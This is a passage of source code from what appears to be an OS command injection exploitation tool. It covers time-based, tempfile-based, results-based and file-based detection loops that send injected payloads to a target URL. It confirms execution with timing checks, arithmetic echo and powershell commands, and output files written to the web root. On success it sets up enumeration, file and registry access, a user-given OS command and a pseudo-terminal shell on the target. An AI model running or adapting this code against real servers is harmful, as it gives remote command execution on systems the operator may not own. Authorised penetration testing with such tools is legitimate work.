        if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
          OUTPUT_TEXTFILE = injector.select_output_filename(technique, tmp_path, TAG)
          # Tried first, on the first pass only - a boundary the oracle confirms needs no delay to
          # prove, and one it cannot confirm is no cheaper to ask about twice.
          if _false_positive_retry == 0:
            from src.core.techniques.tempfile_based import tfb_handler as oracle_handler
            # Unresolved on the way in, exactly as the delay-based confirmation below leaves it -
            # discovered by whichever of the two ends up sending the first request.
            oracle_payload, vuln_parameter = oracle_handler.try_oracle_confirm(separator, prefix, suffix, whitespace, http_request_method, url, "", OUTPUT_TEXTFILE, TAG)
            if oracle_payload:
              payload = oracle_payload
              output_length = len(TAG)
              # Nothing here was measured, so there is no false-positive command or its output to
              # carry forward either - left the way a resumed finding leaves them.
              cmd = shell = output = ""
              exec_time = original_exec_time = timesec
              oracle_confirmed = possibly_vulnerable = True
              # Closes the "Continuing with..." spinner the same way a delay-based confirmation
              # closes its own - nothing here was timed, but the line it left open still needs it.
              checks.injection_process(injection_type, technique, done=True)
              break
          # Reached only once the oracle above has not confirmed the boundary - deferred rather
          # than adjusted at the top of the function, so the notice is not announced for a delay
          # this technique may end up never needing.
          _confirm_threaded_time_retrieval(url, http_request_method, resuming_stored)
          timesec = checks.time_related_timesec()
        # What these payloads cost is part of the answer's time: one that writes a file and reads it
        # back through two interpreters takes about a second before any delay is asked for, while the
        # model it is judged against was built from plain requests. Sampled once with a length that
        # cannot hold, so an answer that was never held back is not read as a delayed one.
        """
        Asked only once an answer has been held back: the same question about a length no answer
        can have. A target that waits for that one too is a slow target rather than one running
        what it was given, and the pair is what tells them apart.
        """
        def _control_answers_on_time():
          if interpreter:
            if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
              control = payloads.decision_alter_interpreter(separator, TAG, control_length, timesec, http_request_method)
            else:
              control = payloads.decision_alter_interpreter(separator, control_length, TAG, OUTPUT_TEXTFILE, timesec, http_request_method)
          else:
            if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
              control = payloads.decision(separator, TAG, control_length, timesec, http_request_method)
            else:
              control = payloads.decision(separator, control_length, TAG, OUTPUT_TEXTFILE, timesec, http_request_method)
          if not control:
            return False
          control_time = requests.perform_injection(prefix, suffix, whitespace, control, "", http_request_method, url)[0]
          if checks.time_related_shell(control_time, timesec):
            return False
          checks.record_probe_response_time(control_time)
          return True

        if not settings.PAYLOAD_BASELINE_SAMPLED:
          settings.PAYLOAD_BASELINE_SAMPLED = True
          impossible = control_length
          if interpreter:
            if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
              probe = payloads.decision_alter_interpreter(separator, TAG, impossible, timesec, http_request_method)
            else:
              probe = payloads.decision_alter_interpreter(separator, impossible, TAG, OUTPUT_TEXTFILE, timesec, http_request_method)
          else:
            if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
              probe = payloads.decision(separator, TAG, impossible, timesec, http_request_method)
            else:
              probe = payloads.decision(separator, impossible, TAG, OUTPUT_TEXTFILE, timesec, http_request_method)
          if probe:
            try:
              probe_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, probe, "", http_request_method, url)
              checks.record_probe_response_time(probe_time)
            except (KeyboardInterrupt, SystemExit):
              raise
            except Exception:
              pass

        """
        The length the tag really has is the one question worth asking: a target running what it
        was given holds its answer back for that length and for no other. Every other length is a
        request spent proving what the control above proves in one, and only once it is needed.
        """
        for output_length in (len(TAG),):
          try:
            # Tempfile-based decision payload (check if host is vulnerable).
            if interpreter:
              if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
                payload = payloads.decision_alter_interpreter(separator, TAG, output_length, timesec, http_request_method)
              else:
                payload = payloads.decision_alter_interpreter(separator, output_length, TAG, OUTPUT_TEXTFILE, timesec, http_request_method)
            else:
              if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
                payload = payloads.decision(separator, TAG, output_length, timesec, http_request_method)
              else:
                payload = payloads.decision(separator, output_length, TAG, OUTPUT_TEXTFILE, timesec, http_request_method)

            if not payload:
              break

            vuln_parameter = ""
            exec_time, vuln_parameter, payload, prefix, suffix = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)

            # Every combination's timing is read, the later ones included: the attempt budget
            # running low says nothing about whether this particular answer was delayed, and the
            # combination that answers is often among the last to be tried.
            if checks.time_related_shell(exec_time, timesec):
              answered_late = True
              # Time related false positive fixation.
              false_positive_fixation = False
              if len(TAG) == output_length:

                # Held back for the length the answer really has and let through for one it
                # cannot have is the shape worth reading: an oracle that answers both the same
                # way is a slow target rather than one running what it was given.
                statistical_anomaly = checks.decision_is_length_based() and not _control_answers_on_time()

                if timesec <= exec_time and not statistical_anomaly:
                  false_positive_fixation = True
                else:
                  false_positive_warning = True

              # Identified false positive warning message.
              if false_positive_warning:
                timesec, false_positive_fixation = checks.time_delay_due_to_unstable_request(timesec)

              checks.injection_process(injection_type, technique, i=i, total=total)

              # Check if false positive fixation is True.
              if false_positive_fixation:
                false_positive_fixation = False
                if false_positive_warning:
                  time.sleep(timesec)
                randv1 = random.randrange(0, 4)
                randv2 = random.randrange(1, 5)
                randvcalc = randv1 + randv2
                # A single character either way: the answer is read back one character at a time,
                # so anything longer costs a request per extra character.
                if settings.SKIP_CALC:
                  randvcalc = random.randrange(0, 10)

                if settings.TARGET_OS == settings.OS.WINDOWS:
                  if interpreter:
                    if settings.SKIP_CALC:
                      cmd = settings.WIN_PYTHON_INTERPRETER + " -c \"print (" + str(randvcalc) + ")\""
                    else:
                      cmd = settings.WIN_PYTHON_INTERPRETER + " -c \"print (" + str(randv1) + " + " + str(randv2) + ")\""
                  else:
                    cmd = "powershell.exe -InputFormat none write (" + str(randvcalc) + ")"
                else:
                  if settings.SKIP_CALC:
                    cmd = "echo " + str(randvcalc)
                  elif technique == settings.INJECTION_TECHNIQUE.TIME_BASED or technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
                    cmd = "expr " + str(randv1) + " + " + str(randv2) + ""
                  else:
                    cmd = "echo $((" + str(randv1) + " + " + str(randv2) + "))"

                # Set the original delay time
                original_exec_time = exec_time

                # Check for false positive results - silent, since this is a per-technique gate on
                # whether to accept/retry the finding, not the one false-positive check reported to
                # the user; that is settings.CHECKING_PARAMETER's own, asked once at the very end.
                # The time-based technique has no output file of its own, and carries the empty one set above.
                exec_time, output = injector.false_positive_check(separator, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, randvcalc, interpreter, exec_time, url_time_response, false_positive_warning, technique, _false_positive_retry + 1, settings.FALSE_POSITIVE_RETRIES, silent=True)

                if checks.time_related_shell(exec_time, timesec):
                  if str(output) == str(randvcalc) and len(TAG) == output_length:
                    possibly_vulnerable = True
                    # Closes the "Testing/Continuing with..." spinner - the silent false-positive
                    # gate above no longer does this as a side effect of its own (now silenced) print.
                    checks.injection_process(injection_type, technique, done=True)
                else:
                  break
              # False positive
              else:
                checks.injection_process(injection_type, technique, i=i, total=total)
                continue
            else:
              # Feed the baseline model even during detection, not just later phases.
              checks.record_probe_response_time(exec_time)
              checks.injection_process(injection_type, technique, i=i, total=total)
              continue

          except KeyboardInterrupt:
            if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and 'cmd' in locals():
              delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
            # Always raises - propagates out to controller.injection_process().
            checks.handle_detection_interrupt(filename, url)

          except SystemExit:
            if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and 'cmd' in locals():
              delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
            raise

          except EOFError:
            checks.EOFError_err_msg()
            if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and 'cmd' in locals():
              delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
            raise

          except Exception:
            if i >= total:
              if no_result is True:
                checks.injection_process(injection_type, technique, done=True)
              else:
                settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
          break

        if possibly_vulnerable:
          break
        # A further pass is for judging again what was answered late once already - a fresh tag
        # cannot make a target delay that never did, and asking every length again over a
        # technique this slow is the most expensive way there is to learn the same thing twice.
        if not answered_late:
          break
    """
    Yaw, got shellz!

    A finding read back from a stored session is not judged again here. What is stored is how long
    that run's answer took, against the delay that run asked for - and this one asks for its own,
    floored by the shortest delay held to be safe. Read against each other, a finding made under a
    shorter delay than the floor is thrown away every time it is resumed.
    """
    if resumed or oracle_confirmed or checks.time_related_shell(exec_time, timesec):
      if (len(TAG) == output_length) and (possibly_vulnerable is True or resumed and int(is_vulnerable) == settings.INJECTION_LEVEL):
        found = True
        no_result = False
        # Export session
        if not resumed:
          shell = ""
          checks.identified_vulnerable_param(url, technique, injection_type, vuln_parameter, payload, http_request_method, filename, counter, checks.finding_title(separator, whitespace, bare_prefix, bare_suffix))
          session_handler.import_injection_points(url, technique, injection_type, filename, separator, shell, vuln_parameter, prefix, suffix, TAG, interpreter, payload, http_request_method, url_time_response, timesec, original_exec_time, output_length, is_vulnerable=settings.INJECTION_LEVEL)
        else:
          whitespace = settings.WHITESPACES[0]
        if not resumed:
          checks.confirm_boundary(bare_prefix, bare_suffix, separator, whitespace)
        if technique == settings.INJECTION_TECHNIQUE.TIME_BASED and not resumed:
          _arm_web_root_probe(injector, separator, settings.MAXLEN, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, url_time_response, technique, "")
        if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
          OUTPUT_TEXTFILE = ""
        # An optimisation only, and it costs a timing model and a delayed request to find - so a
        # resumed finding is replayed as it was stored rather than measured again for it.
        if not resumed:
          url, prefix = probe_skip_testable_value_post_detection(separator, timesec, http_request_method, url, vuln_parameter, whitespace, url_time_response, technique, prefix, TAG, OUTPUT_TEXTFILE)
        # Registered here, run once at quit().
        _register_post_detection_action(lambda: enumeration.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique))
        _register_post_detection_action(lambda: file_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique))
        _register_post_detection_action(lambda: registry_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique))
        if menu.options.os_cmd:
          # Run the command given with '--os-cmd', once, whichever technique got there first.
          def _run_os_cmd(separator=separator, maxlen=maxlen, TAG=TAG, cmd=menu.options.os_cmd, prefix=prefix, suffix=suffix, whitespace=whitespace, timesec=timesec, http_request_method=http_request_method, url=url, vuln_parameter=vuln_parameter, OUTPUT_TEXTFILE=OUTPUT_TEXTFILE, interpreter=interpreter, filename=filename, url_time_response=url_time_response, technique=technique, output=output):
            if settings.OS_CMD_DONE:
              return
            settings.OS_CMD_DONE = True
            enumeration.single_os_cmd_exec(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique)
            if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and len(output) > 1:
              delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
          _register_post_detection_action(_run_os_cmd)
        # Pseudo-Terminal shell
        if pseudo_terminal_shell(injector, separator, maxlen, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique, no_result, timesec, payload, OUTPUT_TEXTFILE, url_time_response) == None:
          continue
        else:
          return

  return exit_handler(no_result)
    
"""
The main results based exploitation process.

Nothing here waits on the delay ('--time-sec', or the one '--tor' and '--unstable' raise): it is the
time-related techniques' alone, and an answer read from the page, or from the file written for it, is
there once the request returns.
The one wait left is the reload asked for with '--url-reload', which takes the delay where it is
longer than its own five seconds.
"""
def do_results_based_process(url, timesec, filename, http_request_method, injection_type, technique):

  shell = False
  counter = 1
  exit_loops = False
  no_result = True
  # Left unset where a stored technique was expected to resume outright - computed lazily below if
  # a 'StoredWebRootConflict' sends that attempt back to the fresh detection path after all.
  tmp_path = None

  if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED:
    try:
      import html
      unescape = html.unescape
    except ImportError:  # Python 2
      unescape = _html_parser.HTMLParser().unescape
    from src.core.techniques.results_based import rb_injector as injector
    from src.core.techniques.results_based import rb_payloads as payloads

  elif technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
    from src.core.eval import eb_injector as injector
    from src.core.eval.payloads import classic as payloads
  else:
    from src.core.techniques.file_based import fb_injector as injector
    payloads = checks.file_based_payloads()

  # Calculate all possible combinations
  if technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
    # Built fresh rather than wrapped in place: this runs once per parameter, and rewriting the
    # lists themselves would wrap what the previous parameter already wrapped - '${${exec((' by the
    # second one, and a prefix list growing without bound behind it. Both lists reach the other two
    # evaluation-sink techniques through 'sink_boundaries()', so the damage would not stay here.
    prefixes = checks.eval_prefixes()
    suffixes = settings.EVAL_SUFFIXES
    separators = settings.EVAL_SEPARATORS
  else:
    prefixes, suffixes, separators = checks.sink_boundaries()
    separators = checks.chainable_separators(separators)

  if not settings.LOAD_SESSION or technique not in settings.STORED_TECHNIQUES:
    _announce_technique(injection_type, technique)
    if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
      url_time_response = 0
      tmp_path = checks.check_tmp_path(url, timesec, filename, http_request_method, url_time_response)

  checks.prime_whitespace_tampers()
  whitespaces = checks.whitespaces_left(technique)

  prefixes, suffixes, separators, whitespaces = _prioritize_confirmed_boundary(prefixes, suffixes, separators, whitespaces)

  TAG = ''.join(random.choice(string.ascii_uppercase) for i in range(6))
  # Only the classic technique leaves its pipe payloads open, to read the result off the response.
  combinations = list(_boundary_combinations(whitespaces, prefixes, suffixes, separators, keep_output=technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED, grammar_separators=checks.grammar_separators(), wrappers=checks.substitution_boundaries() if technique == settings.INJECTION_TECHNIQUE.FILE_BASED else ()))
  i = 0
  total = len(combinations)
  """
  After this many failed writes the temporary directory is offered instead of the web root. A set
  of boundaries small enough to get through is gone through in full first: the one that answers is
  as likely to be the last of them as any other, and stopping one short of it is what makes a
  perfectly writable web root look unwritable.

  Worked out per technique and per target rather than written back to the option, whose value would
  otherwise be the first boundary space to reach here - a Windows target leaves fewer combinations
  than a Unix-like one, and the next target would be given up on before its own were exhausted.
  """
  if menu.options.failed_tries is None:
    failed_tries = min(total, settings.MAX_FAILED_TRIES)
  else:
    failed_tries = int(menu.options.failed_tries)
  temp_folder_tried = False
  for whitespace, prefix, suffix, separator in combinations:
    bare_prefix = prefix
    bare_suffix = suffix
    """
    The whitespace goes in as a space.

    Encoding it here is the last of the pre-encoding the payloads used to do, and it survives only
    where the carrier is URL-decoded by the target. A JSON or XML body is not - the target reads
    '%20' as three characters, the command it is part of is not a command, and the technique looks
    inapplicable. Encoded once at the end, with everything else, it is right for either.
    """
    # Check injection state
    settings.DETECTION_PHASE = True
    settings.EXPLOITATION_PHASE = False
    # If a previous session is available for this specific technique.
    resumed = False
    stored_row = settings.STORED_TECHNIQUES.get(technique) if settings.LOAD_SESSION else None
    if stored_row:
      try:
        url, technique, injection_type, separator, shell, vuln_parameter, prefix, suffix, TAG, interpreter, payload, http_request_method, url_time_response, timesec, exec_time, output_length, is_vulnerable = session_handler.apply_stored_technique(stored_row, url)
        url, prefix = session_handler.reapply_testable_value(url, vuln_parameter, http_request_method, prefix)
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          settings.FILE_BASED_STATE = True
          checks.check_for_stored_tamper(payload)
          tmp_path = ""
          OUTPUT_TEXTFILE = injector.select_output_filename(technique, tmp_path, TAG, prompt=False)
          if re.findall(settings.DIRECTORY_REGEX,payload):
            filepath = re.findall(settings.DIRECTORY_REGEX,payload)[0]
            settings.WEB_ROOT = os.path.dirname(filepath)
            settings.CUSTOM_WEB_ROOT = True
          tmp_path = checks.check_tmp_path(url, timesec, filename, http_request_method, url_time_response)
        elif technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
          tfb_handler.exploitation(url, timesec, filename, tmp_path, http_request_method, url_time_response)
        else:
          if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED:
            settings.RESULTS_BASED_STATE = True
          elif technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
            settings.EVAL_BASED_STATE = True
          checks.check_for_stored_tamper(payload)
        resumed = True
      except TypeError:
        checks.error_loading_session_file()
      except session_handler.StoredWebRootConflict:
        pass

    if not resumed:
      i = i + 1
      # Check for bad combination of prefix and separator
      combination = prefix + separator
      if combination in settings.JUNK_COMBINATION:
        prefix = ""

      if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
        if tmp_path is None:
          url_time_response = 0
          tmp_path = checks.check_tmp_path(url, timesec, filename, http_request_method, url_time_response)
        # The output file for file-based injection technique.
        OUTPUT_TEXTFILE = injector.select_output_filename(technique, tmp_path, TAG)
      else:
        randv1 = random.randrange(100)
        randv2 = random.randrange(100)
        randvcalc = randv1 + randv2

      # Define alternative interpreter
      interpreter = menu.options.interpreter
      try:
        # File-based decision payload (check if host is vulnerable).
        if interpreter:
          if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
            payload = payloads.decision_alter_interpreter(separator, TAG, OUTPUT_TEXTFILE)
          else:
            payload = payloads.decision_alter_interpreter(separator, TAG, randv1, randv2)
        else:
          if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
            payload = payloads.decision(separator, TAG, OUTPUT_TEXTFILE)
          else:
            # Classic decision payload (check if host is vulnerable).
            payload = payloads.decision(separator, TAG, randv1, randv2)

        # No payload for this separator - cmd.exe cannot chain on it, so there is nothing to send.
        if not payload:
          checks.injection_process(injection_type, technique, done=bool(no_result and i >= total), i=i, total=total)
          continue

        vuln_parameter = ""
        response, vuln_parameter, payload, prefix, suffix = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          checks.remember_unconfirmed_file(OUTPUT_TEXTFILE)
        else:
          # Try target page reload (if it is required).
          if settings.URL_RELOAD:
            response = requests.url_reload(url, timesec)
          # Evaluate test results.
          shell = injector.injection_test_results(response, TAG, randvcalc, technique, payload)
          done = bool(shell) or (no_result and i >= total)
          checks.injection_process(injection_type, technique, done=done, i=i, total=total)
          # Armed, not fired: the boundary this technique was confirmed on is in hand here and
          # nowhere near the file-based technique that needs the document root, so what can carry a
          # command is kept for it to ask with - and only where the root is not already settled.
          if shell and not settings.USER_APPLIED_WEB_ROOT and not settings.WEB_ROOT_SETTLED_ONCE:
            # Neither an output file nor a baseline response time of its own: only the file-based
            # technique writes one, and only the time-related ones measure the other - this is armed
            # on the techniques that read their answer straight off the page, which need neither.
            #
            # 'results_based_injector' because of when it is called rather than what it is: the
            # time-based technique has run by then and left its own flag standing, and the injector
            # kept here reads the page back - handed the time-related argument list, it raises.
            settings.WEB_ROOT_PROBE = execution.make_simple_execute_cmd(injector, separator, 0, TAG, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, interpreter, filename, 0, technique, "", results_based_injector=True)
            settings.WEB_ROOT_PROBE_TIME_RELATED = False
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          try:
            output = injector.injection_output(url, OUTPUT_TEXTFILE, timesec, technique)
            response = checks.get_response(output)
            if type(response) is bool:
              html_data = ""
            else:
              html_data = checks.process_page_content(response, action="decode", guard=TAG)
              # The marker written here is what the file holds until a command overwrites it, so it
              # is remembered as such - a command the target never runs leaves it in place, and the
              # read that follows would otherwise hand it back as that command's own output.
              injector.remember_output_file(response)
            shell = re.findall(r"" + TAG + "", str(html_data))
            # A file holding the payload itself was written by a redirection alone: the text was printed, not run.
            if checks.payload_only_printed(html_data, TAG):
              shell = []
              checks.unconfirmed_file_seen(OUTPUT_TEXTFILE)
            elif type(response) is not bool and not html_data.strip():
              checks.unconfirmed_file_seen(OUTPUT_TEXTFILE, output)
            if len(shell) == 0 :
              raise _urllib.error.HTTPError(url, int(settings.NOT_FOUND_ERROR), 'Error', {}, None)
            else:
              if shell[0] == TAG:
                checks.injection_process(injection_type, technique, done=True)

          except _urllib.error.HTTPError as e:
            if str(e.getcode()) == settings.NOT_FOUND_ERROR:
              if settings.CALL_TMP_BASED is True:
                exit_loops = True
                dest_dir = os.path.dirname(menu.options.file_dest.replace("\\", "/"))
                tmp_path = checks.normalize_target_dir(dest_dir)
                checks.tfb_controller(no_result, url, timesec, filename, tmp_path, http_request_method, url_time_response)
                raise
              # Show an error message, after N failed tries.
              # Use the "/tmp/" directory for tempfile-based technique.
              elif (i == failed_tries and no_result is True) or (i == total):
                """
                A directory-choice menu left more candidates untried - move on to the next one
                before ever offering "/tmp/". Done as a fresh call, not a 'continue' in place: 'i'
                only ever counted up against the one 'combinations' list this call already built,
                and the 'for' loop walking it does not rewind because a counter did - resetting 'i'
                alone tried the new root against whatever few combinations were left in that same
                exhausted pass, not a fair run of its own, and read as "still not injectable" after
                barely trying. A fresh call builds its own list and its own count from zero.
                """
                if not settings.USER_APPLIED_WEB_ROOT and settings.WEB_ROOT_CANDIDATES:
                  settings.CUSTOM_WEB_ROOT = False
                  checks.custom_web_root(url, timesec, filename, http_request_method, url_time_response)
                  return do_results_based_process(url, timesec, filename, http_request_method, injection_type, technique)
                # Offered before giving up rather than instead of the last combinations: where
                # there are fewer of those than '--failed-tries' allows, every one of them is
                # still tried, and the temporary directory is what follows them failing.
                # Truthy means the tempfile-based fallback already handled it - stop here.
                # Once per sweep, and the directory under test is put back for what is left of it.
                if not temp_folder_tried:
                  temp_folder_tried, web_root = True, settings.WEB_ROOT
                  if checks.use_temp_folder(no_result, url, timesec, filename, http_request_method, url_time_response):
                    return True
                  settings.WEB_ROOT = web_root
                if i == total:
                  if checks.finalize(exit_loops, no_result, i, total, injection_type, technique, shell):
                    continue
                  else:
                    raise
              else:
                if checks.finalize(exit_loops, no_result, i, total, injection_type, technique, shell):
                  continue
                else:
                  raise

            elif str(e.getcode()) == settings.UNAUTHORIZED_ERROR:
              err_msg = "You need authorization to access this page: '" + settings.DEFINED_WEBROOT + "'."
              settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
              checks.quit(filename, url, hard_exit=False)

            elif str(e.getcode()) == settings.FORBIDDEN_ERROR:
              err_msg = "You do not have access to this page: '" + settings.DEFINED_WEBROOT + "'."
              settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
              checks.quit(filename, url, hard_exit=False)

      except KeyboardInterrupt:
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          # Delete previous shell (text) files (output)
          if 'vuln_parameter' in locals():
            delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
        else:
          settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
        # Always raises; let injection_process() handle the skip/end/next/quit action.
        checks.handle_detection_interrupt(filename, url)

      except SystemExit:
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          if 'vuln_parameter' in locals():
            delete_previous_shell(separator, TAG, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique)
        else:
          settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
        raise

      except _urllib.error.URLError as e:
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          warn_msg = "It seems you do not have permission to "
          warn_msg += "read and/or write files in directory '" + settings.WEB_ROOT + "'."
          settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))
          err_msg = str(e).replace(": "," (") + ")."
          if settings.VERBOSITY_LEVEL >= 2:
            settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
          settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
          # Provide custom server's root directory.
          if not settings.USER_APPLIED_WEB_ROOT:
            settings.CUSTOM_WEB_ROOT = False
            checks.custom_web_root(url, timesec, filename, http_request_method, url_time_response)
          continue

      except EOFError:
        checks.EOFError_err_msg()
        raise

      except Exception:
        if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
          raise
        else:
          continue

    # Yaw, got shellz!
    # Do some magic tricks!
    if shell and not resumed:
      # Re-verify with a fresh marker/pair each round - left unannounced, since the parameter as a
      # whole gets one such announcement of its own once every technique has had its turn.
      verified = True
      if technique == settings.INJECTION_TECHNIQUE.FILE_BASED and settings.TARGET_OS != settings.OS.WINDOWS:
        # One write + one fetch for all rounds, not a cycle per round.
        verify_tags = [''.join(random.choice(string.ascii_uppercase) for _ in range(6)) for _ in range(settings.RESULTS_BASED_VERIFY_ROUNDS)]
        if interpreter:
          verify_payload = payloads.decision_combined_alter_interpreter(separator, verify_tags, OUTPUT_TEXTFILE)
        else:
          verify_payload = payloads.decision_combined(separator, verify_tags, OUTPUT_TEXTFILE)
        requests.perform_injection(prefix, suffix, whitespace, verify_payload, "", http_request_method, url)
        verify_response = injector.fetch_output_response(url, OUTPUT_TEXTFILE, timesec, technique)
        verify_html_data = "" if verify_response is None or type(verify_response) is bool else checks.process_page_content(verify_response, action="decode", guard=verify_tags[0])
        # The markers written just now are the last thing in the file before a command is, so this
        # is what the file still holds if the first command never reaches the target.
        injector.remember_output_file(verify_response)
        # Tags must appear in order - rules out a stale/cached file.
        verified = re.search(r"" + r".*?".join(verify_tags) + r"", str(verify_html_data), re.DOTALL) is not None
        verified = verified and not checks.payload_only_printed(verify_html_data, verify_tags[0])
      else:
        for _verify_round in range(settings.RESULTS_BASED_VERIFY_ROUNDS):
          verify_tag = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
          if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
            if interpreter:
              verify_payload = payloads.decision_alter_interpreter(separator, verify_tag, OUTPUT_TEXTFILE)
            else:
              verify_payload = payloads.decision(separator, verify_tag, OUTPUT_TEXTFILE)
            requests.perform_injection(prefix, suffix, whitespace, verify_payload, "", http_request_method, url)
            verify_response = injector.fetch_output_response(url, OUTPUT_TEXTFILE, timesec, technique)
            verify_html_data = "" if verify_response is None or type(verify_response) is bool else checks.process_page_content(verify_response, action="decode", guard=verify_tag)
            injector.remember_output_file(verify_response)
            verify_shell = re.findall(r"" + verify_tag + "", str(verify_html_data))
            verified = bool(verify_shell) and verify_shell[0] == verify_tag
          else:
            verify_randv1 = random.randrange(100)
            verify_randv2 = random.randrange(100)
            verify_randvcalc = verify_randv1 + verify_randv2
            if interpreter:
              verify_payload = payloads.decision_alter_interpreter(separator, verify_tag, verify_randv1, verify_randv2)
            else:
              verify_payload = payloads.decision(separator, verify_tag, verify_randv1, verify_randv2)
            verify_response, _, verify_payload, _, _ = requests.perform_injection(prefix, suffix, whitespace, verify_payload, "", http_request_method, url)
            if settings.URL_RELOAD:
              verify_response = requests.url_reload(url, timesec)
            verified = bool(injector.injection_test_results(verify_response, verify_tag, verify_randvcalc, technique, verify_payload))
          if not verified:
            break
      if not verified:
        checks.unexploitable_point()
        shell = False
      elif technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED and settings.PRINTED_ESCAPE_LEFT and not interpreter:
        # Kept only where the same finding is made with it and the output comes back clean.
        tampers = checks.tamper_state()
        if checks.adopt_echo_printer():
          echo_payload = payloads.decision(separator, TAG, randv1, randv2)
          echo_response, _, echo_payload, _, _ = requests.perform_injection(prefix, suffix, whitespace, echo_payload, "", http_request_method, url)
          if injector.injection_test_results(echo_response, TAG, randvcalc, technique, echo_payload) and not settings.PRINTED_ESCAPE_LEFT:
            payload = echo_payload
          else:
            checks.restore_tamper_state(tampers)
    if shell:
      found = True
      no_result = False
      if technique == settings.INJECTION_TECHNIQUE.FILE_BASED:
        checks.forget_unconfirmed_files([settings.WEB_ROOT + OUTPUT_TEXTFILE])
      # Export session
      if not resumed:
        checks.identified_vulnerable_param(url, technique, injection_type, vuln_parameter, payload, http_request_method, filename, counter, checks.finding_title(separator, whitespace, bare_prefix, bare_suffix))
        session_handler.import_injection_points(url, technique, injection_type, filename, separator, shell[0], vuln_parameter, prefix, suffix, TAG, interpreter, payload, http_request_method, url_time_response=0, timesec=0, exec_time=0, output_length=0, is_vulnerable=settings.INJECTION_LEVEL)
      else:
        whitespace = settings.WHITESPACES[0]
      if not resumed:
        checks.confirm_boundary(bare_prefix, bare_suffix, separator, whitespace)
      cmd = maxlen =  ""
      if not 'url_time_response' in locals():
        url_time_response = ""
      if technique != settings.INJECTION_TECHNIQUE.FILE_BASED:
        OUTPUT_TEXTFILE = ""
      # Registered here, run once at quit().
      _register_post_detection_action(lambda: enumeration.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique))
      _register_post_detection_action(lambda: file_access.stored_session(separator, maxlen, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, url_time_response, technique))
